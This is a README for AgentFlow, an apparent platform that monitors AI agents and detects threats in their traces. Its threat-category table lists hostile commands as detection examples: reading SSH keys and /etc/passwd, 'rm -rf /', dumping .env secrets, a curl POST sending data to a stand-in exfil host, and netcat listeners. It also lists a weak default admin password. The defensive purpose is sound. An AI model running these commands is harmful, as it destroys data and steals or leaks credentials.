<p align="center">
  <img src="docs/images/overview.png" alt="AgentFlow Dashboard" width="100%" />
</p>

<h1 align="center">⚡ AgentFlow</h1>

<p align="center">
  <strong>AI Agent Observability & Security Platform</strong><br/>
  Real-time monitoring, threat detection, and security scoring for autonomous AI agents<br/>
  Powered by <a href="https://github.com/timeplus-io/proton">Timeplus Proton</a> streaming SQL engine
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Next.js-16-black?logo=next.js" />
  <img src="https://img.shields.io/badge/TypeScript-5.0-blue?logo=typescript" />
  <img src="https://img.shields.io/badge/Proton-Streaming_SQL-6C3AED?logo=data:image/svg+xml;base64,..." />
  <img src="https://img.shields.io/badge/License-MIT-green" />
</p>

---

## 🎯 What is AgentFlow?

AgentFlow is a production-grade observability platform designed specifically for **autonomous AI agents**. As organizations deploy AI agents (OpenClaw, Claude Code, Langsmith, custom LLM-powered agents) into production, they need real-time visibility into:

- **What are my agents doing?** — Every LLM call, tool invocation, and reasoning step
- **How much is it costing?** — Per-agent token usage, cost tracking, model breakdowns
- **Is anything malicious happening?** — Unauthorized file access, data exfiltration, credential theft
- **Can I block threats in real-time?** — Proactive security enforcement, not just passive monitoring

AgentFlow answers all of these with sub-second latency powered by Timeplus Proton's streaming SQL engine.

---

## 📸 Screenshots

### Overview Dashboard
Real-time KPIs, token velocity chart, security scorecard, and live alert banner showing detected threats.

![Overview Dashboard](docs/images/overview.png)

**Key Features:**
- **5 KPI Cards** — Active agents, total cost, token usage, anomalies detected, blocked actions
- **Token Velocity Chart** — Live-updating area chart showing token consumption over time
- **Security Gauge** — SVG circular gauge with animated arc showing real-time security grade (A→F)
- **Threat Alert Banner** — Red banner slides in when malicious activity is detected, showing exact command
- **Live Indicator** — Green pulse showing real-time Proton connection status

---

### Agent Inventory
Per-agent performance cards showing model, trace count, cost, and security grade.

![Agents Page](docs/images/agents.png)

**Key Features:**
- **Agent Cards** — Each monitored agent gets a card showing traces, tokens, cost, anomalies
- **Security Grade Badge** — Color-coded A/B/C/D/F grade per agent
- **Model Info** — Shows which LLM model each agent uses (GPT-4, Claude, etc.)
- **Status Indicators** — Real-time ACTIVE/IDLE/TERMINATED status with timestamps
- **Live Updates** — Cards update automatically as new traces arrive

---

### Security Scorecard
Threat detection, scoring, and policy enforcement across 5 security categories.

![Security Page](docs/images/security.png)

**Key Features:**
- **Security Score Gauge** — Large SVG ring showing overall security health (0-100)
- **5 Category Breakdown** — File System Access, Network Egress, Shell Execution, Secrets Access, Data Exfiltration
- **Per-Category Scores** — Each category shows score, event count, and latest threat details
- **CRITICAL/SAFE Badges** — Instant visual status for each security domain
- **Aggregate Stats** — Total anomalies and blocked actions across all agents

---

### Trace Explorer
Full trace log with search, multi-filter, and expandable row details.

![Traces Page](docs/images/traces.png)

**Key Features:**
- **Search Bar** — Full-text search across agent names, actions, and details
- **Multi-Filter** — Filter by agent, status (success/warning/failed), malicious/safe
- **Color-Coded Rows** — Malicious traces highlighted with red left border
- **Status Badges** — Color-coded SUCCESS, WARNING, FAILED badges
- **Expandable Details** — Click any row to see trace ID, session, model, latency, cost, tags
- **Token Count** — Per-trace token usage in the rightmost column

---

### Alert Timeline
Security alert timeline with severity filtering and response tracking.

![Alerts Page](docs/images/alerts.png)

**Key Features:**
- **4 KPI Cards** — Total alerts, critical count, blocked count, active alerts
- **Severity Filtering** — Filter by Critical, High, Medium, Low severity
- **BLOCKED Badges** — Red badges on alerts that were automatically blocked
- **Threat Details** — Full command/action that triggered the alert
- **Agent Attribution** — Which agent caused each alert, when, and what action type

---

### Settings & Architecture
Platform configuration, Proton connection settings, OTel collector config, and production architecture diagram.

![Settings Page](docs/images/settings.png)

**Key Features:**
- **Production Architecture Diagram** — ASCII visualization of the full data pipeline
- **Proton Connection Config** — Host, HTTP port, native port, database, stream name
- **OTel Collector Config** — OTLP HTTP/gRPC endpoints, service name, export format
- **Alert Webhook Config** — Slack webhook URL, cooldown, thresholds, auto-block toggle
- **Security Policy Config** — Enable/disable secrets detection, shell guards, exfiltration detection
- **Quick Deploy** — One-command `docker compose up` instructions

---

## 🏗️ Architecture

```
┌─────────────────────┐     ┌──────────────────┐     ┌─────────────────┐
│   AI Agent Fleet    │     │  OTel Collector   │     │ Timeplus Proton │
│                     │────▶│                   │────▶│                 │
│ • OpenClaw          │     │ • OTLP Receiver   │     │ • Streaming SQL │
│ • Claude Code       │     │ • Batch Processor │     │ • agent_traces  │
│ • Langsmith         │     │ • Proton Exporter │     │ • MV: alerts    │
│ • Custom Agents     │     │                   │     │ • MV: stats     │
└─────────────────────┘     └──────────────────┘     └────────┬────────┘
                                                              │
                                                              │ SSE / REST
                                                              ▼
                                                    ┌─────────────────┐
                                                    │  AgentFlow UI   │
                                                    │                 │
                                                    │ • Overview      │
                                                    │ • Agents        │
                                                    │ • Security      │
                                                    │ • Traces        │
                                                    │ • Alerts        │
                                                    │ • Settings      │
                                                    └─────────────────┘
```

### Data Flow

1. **Agents** emit traces via HTTP POST to `/api/ingest` (OTel-compatible JSON)
2. **Ingest API** validates, enriches with trace IDs, and stores in Proton streaming tables
3. **Materialized Views** automatically compute security alerts, agent stats, and token velocity
4. **Dashboard** renders real-time data with sub-second latency via SSE/polling

---

## 🚀 Quick Start

### One-Command Deploy (Docker)

```bash
# Start everything: Proton + Dashboard + Simulator
docker compose up

# Dashboard → http://localhost:3000
# Proton REST → http://localhost:8123
```

### Local Development

```bash
# Install dependencies
npm install

# Start the dashboard
npm run dev

# In a separate terminal, start the agent simulator
node simulator/demo.js

# Open http://localhost:3000
```

### Send Custom Traces

```bash
curl -X POST http://localhost:3000/api/ingest \
  -H "Content-Type: application/json" \
  -d '{
    "agent_id": "my-agent",
    "agent_name": "My Custom Agent",
    "action": "tool_call",
    "status": "success",
    "details": "read_file config.json",
    "is_malicious": false,
    "token_usage": 42,
    "model": "gpt-4o",
    "latency_ms": 150
  }'
```

---

## 📋 Proton Streaming SQL Schema

AgentFlow uses Timeplus Proton for production-grade streaming analytics. The schema is auto-initialized via `proton-init/init.sql`:

```sql
-- Append-only trace stream
CREATE STREAM agent_traces (
    id                  string,
    timestamp           datetime64(3),
    agent_id            string,
    agent_name          string,
    action              string,
    status              string,
    details             string,
    is_malicious        bool,
    token_usage         uint32,
    cost                float64,
    latency_ms          uint32,
    model               string,
    tags                array(string)
);

-- Auto-generated security alerts
CREATE MATERIALIZED VIEW security_alerts AS
SELECT id, timestamp, agent_id, details,
  CASE
    WHEN details ILIKE '%rm -rf%' THEN 'critical'
    WHEN details ILIKE '%.env%'   THEN 'high'
    ELSE 'medium'
  END AS severity
FROM agent_traces
WHERE is_malicious = true;

-- Per-minute agent stats (tumbling window)
CREATE MATERIALIZED VIEW agent_stats_1m AS
SELECT
    window_start, agent_id,
    count() AS trace_count,
    sum(token_usage) AS total_tokens,
    avg(latency_ms) AS avg_latency
FROM tumble(agent_traces, timestamp, INTERVAL 1 MINUTE)
GROUP BY window_start, agent_id;
```

---

## 🔒 Security Categories

AgentFlow automatically classifies threats into 5 categories:

| Category | What It Detects | Examples |
|----------|----------------|----------|
| **File System Access** | Unauthorized file reads/writes | `read_file ~/.ssh/id_rsa`, `cat /etc/passwd` |
| **Shell Execution** | Destructive system commands | `sudo rm -rf /`, `chmod 777`, `kill -9` |
| **Secrets Access** | Credential and key theft | `cat .env.production`, `read API_KEY` |
| **Data Exfiltration** | Outbound data transfer | `curl -X POST external.io/exfil -d @data` |
| **Network Egress** | Suspicious outbound connections | `wget malicious-host.io`, `nc -l 4444` |

---

## 🤖 Supported Agent Platforms

AgentFlow monitors any AI agent that emits traces. Built-in simulator includes:

| Agent | Model | Use Case |
|-------|-------|----------|
| **OpenClaw** | GPT-4 Turbo | Contract analysis, document review |
| **Claude Code** | Claude Sonnet 4 | Code generation, refactoring, testing |
| **Langsmith** | GPT-4o | Evaluation pipelines, dataset scoring |
| **Infrastructure Monitor** | GPT-4 Turbo | K8s monitoring, log analysis, incident response |

---

## 🛠️ Tech Stack

| Layer | Technology |
|-------|-----------|
| **Frontend** | Next.js 16, TypeScript, Tailwind CSS, Framer Motion |
| **Charts** | Recharts (real-time area charts) |
| **Icons** | Lucide React |
| **Auth** | NextAuth.js (JWT + Credentials, RBAC, session revocation) |
| **Backend** | Next.js API Routes (serverless) |
| **Database** | Timeplus Proton (streaming SQL) |
| **Alerting** | Slack, PagerDuty, custom webhook (multi-channel with DLQ) |
| **Monitoring** | Prometheus-compatible `/api/metrics` endpoint |
| **Deployment** | Docker Compose (Proton + App + Caddy TLS) |

---

## 📁 Project Structure

```
agentflow/
├── src/
│   ├── app/
│   │   ├── (dashboard)/
│   │   │   ├── layout.tsx          # Dashboard layout with sidebar + SessionProvider
│   │   │   ├── page.tsx            # Overview dashboard (KPIs, charts, live feed)
│   │   │   ├── agents/page.tsx     # Agent inventory
│   │   │   ├── security/page.tsx   # Security scorecard
│   │   │   ├── traces/page.tsx     # Trace explorer
│   │   │   ├── alerts/page.tsx     # Alert timeline
│   │   │   └── settings/page.tsx   # Platform settings
│   │   ├── api/
│   │   │   ├── ingest/route.ts     # Trace ingestion (rate limited, idempotent)
│   │   │   ├── sse/route.ts        # Server-Sent Events (real-time push)
│   │   │   ├── health/route.ts     # Health check (circuit breaker status)
│   │   │   ├── stats/route.ts      # Dashboard stats API
│   │   │   ├── traces/route.ts     # Filtered traces API
│   │   │   ├── metrics/route.ts    # Prometheus metrics endpoint
│   │   │   ├── config/route.ts     # Read-only config (RBAC-guarded)
│   │   │   ├── admin/audit/        # Audit log viewer (admin only)
│   │   │   ├── admin/export/       # CSV/JSON data export (admin only)
│   │   │   ├── admin/dlq/          # Dead letter queue management
│   │   │   ├── alerts/acknowledge/ # Alert acknowledgement
│   │   │   ├── auth/[...nextauth]/ # NextAuth handler
│   │   │   └── v1/                 # Versioned API aliases
│   │   ├── login/page.tsx          # Login page
│   │   ├── globals.css             # Design system (glassmorphism)
│   │   └── layout.tsx              # Root layout + SEO
│   ├── components/
│   │   ├── sidebar.tsx             # Collapsible nav + health status
│   │   ├── header.tsx              # Page header with live indicator
│   │   ├── kpi-card.tsx            # Animated metric cards
│   │   ├── security-gauge.tsx      # SVG security gauge
│   │   ├── trace-row.tsx           # Trace row component
│   │   ├── toast.tsx               # Global toast notification system
│   │   └── error-boundary.tsx      # React error boundary
│   ├── lib/
│   │   ├── store.ts                # TraceStore (Memory + Proton dual-backend)
│   │   ├── security-engine.ts      # 20-rule threat detection engine
│   │   ├── proton.ts               # Proton client with circuit breaker
│   │   ├── auth.ts                 # Auth config (JWT, lockout, revocation)
│   │   ├── rbac.ts                 # Role-based access control (3 roles, 10 perms)
│   │   ├── alerter.ts              # Multi-channel alerting with DLQ
│   │   ├── state-store.ts          # Shared state (Memory/Redis) for scaling
│   │   ├── metrics.ts              # Prometheus counters/gauges/histograms
│   │   ├── audit.ts                # Audit trail
│   │   ├── guard.ts                # RBAC route guard
│   │   ├── logger.ts               # Structured JSON logger
│   │   ├── shutdown.ts             # Graceful shutdown handler
│   │   ├── retention.ts            # Data retention policies
│   │   ├── types.ts                # Shared TypeScript types
│   │   ├── use-sse.ts              # SSE React hook (auto-reconnect)
│   │   └── sidebar-context.tsx     # Sidebar state context
│   └── middleware.ts               # Auth + security headers + CORS
├── tests/
│   ├── unit.test.mjs               # 285 unit tests
│   └── integration.test.mjs        # 130 integration tests
├── simulator/
│   └── demo.js                     # Multi-agent traffic simulator
├── proton-init/
│   └── init.sql                    # Proton schema + materialized views
├── docker-compose.yml              # One-command deploy (dev + production profiles)
├── Dockerfile                      # Multi-stage production build
└── README.md
```

---

## 🔐 Enterprise Features

| Feature | Details |
|---|---|
| **Authentication** | NextAuth JWT + credentials, bcrypt hashed passwords |
| **RBAC** | 3 roles (admin/operator/viewer), 10 permissions, enforced on all routes |
| **Login Lockout** | 5 failed attempts → 15 minute lockout |
| **Session Revocation** | Instant token blacklist — revoke single or all sessions |
| **Rate Limiting** | 300 req/min per agent, standard headers |
| **Idempotency** | SDK retry-safe via `Idempotency-Key` header |
| **Body Size Limit** | 64KB streaming limit (supports chunked transfer) |
| **Multi-Channel Alerts** | Slack, PagerDuty, custom webhook with DLQ + retry |
| **Audit Trail** | Every admin action logged with user, IP, timestamp |
| **Circuit Breaker** | Auto-failover from Proton to in-memory on connection loss |
| **Graceful Shutdown** | SIGTERM drain, health returns 503 during shutdown |
| **Horizontal Scaling** | Shared state store (Memory → Redis with 1 env var) |
| **Prometheus Metrics** | `GET /api/metrics` — counters, gauges, histograms |
| **Security Headers** | CSP, HSTS, X-Frame-Options, CORS, correlation IDs |

### Environment Variables

| Variable | Default | Description |
|---|---|---|
| `NEXTAUTH_SECRET` | *(required in prod)* | JWT signing secret — app exits if missing in production |
| `ADMIN_PASSWORD` | `agentflow2026` | Admin login password (bcrypt hashed) |
| `AGENTFLOW_API_KEY` | *(optional)* | API key for `/api/ingest` route |
| `STATE_BACKEND` | `memory` | State store backend — set `redis` for horizontal scaling |
| `REDIS_URL` | `redis://localhost:6379` | Redis connection URL (when `STATE_BACKEND=redis`) |
| `STORE_MODE` | `memory` | Data store — `memory` or `proton` |
| `PROTON_HOST` | `localhost` | Proton server hostname |
| `PROTON_PORT` | `8123` | Proton HTTP port |
| `ALERT_WEBHOOK_URL` | *(optional)* | Slack/PagerDuty webhook URL |
| `LOG_LEVEL` | `info` | Log level (debug/info/warn/error) |

---

## 🧪 Testing

```bash
# Run 285 unit tests
node tests/unit.test.mjs

# Run 130 integration tests (imports real modules)
npx tsx tests/integration.test.mjs

# TypeScript check
npx tsc --noEmit

# Production build
npx next build
```

**Total: 415 tests, 0 failures, 0 TypeScript errors.**

---

## 🔮 Roadmap

- [x] **RBAC** — 3 roles, 10 permissions, enforced on every route
- [x] **Webhook Alerts** — Slack, PagerDuty, custom webhook with DLQ
- [x] **SSE Streaming** — Real-time push via Server-Sent Events
- [x] **Session Revocation** — Token blacklist for instant invalidation
- [x] **Horizontal Scaling** — Shared state store (Memory/Redis)
- [ ] **OTel Native Ingestion** — Accept OpenTelemetry protobuf format directly
- [ ] **Interceptor Mode** — Block malicious actions before execution, not just detect
- [ ] **Agent Session Timeline** — Waterfall/swimlane visualization of agent execution
- [ ] **OIDC/SAML SSO** — Enterprise SSO integration

---

## 👨‍💻 Created By

**Bala Vignesh S** — [GitHub](https://github.com/SBALAVIGNESH123)

Core contributor to [Timeplus Proton](https://github.com/timeplus-io/proton) — the open-source streaming SQL engine.

- 🏗️ Built [ProtonX](https://github.com/SBALAVIGNESH123/GmsCore) — 1,129-file C++ analytical database engine
- 🔧 Authored Proton PRs: [#1140](https://github.com/timeplus-io/proton/pull/1140), [#1124](https://github.com/timeplus-io/proton/pull/1124) (NativeLog retention, distributed query routing)
- 📊 Created [ProtonFlow](https://github.com/SBALAVIGNESH123/proton-flow) — streaming analytics platform

---

## 📄 License

MIT
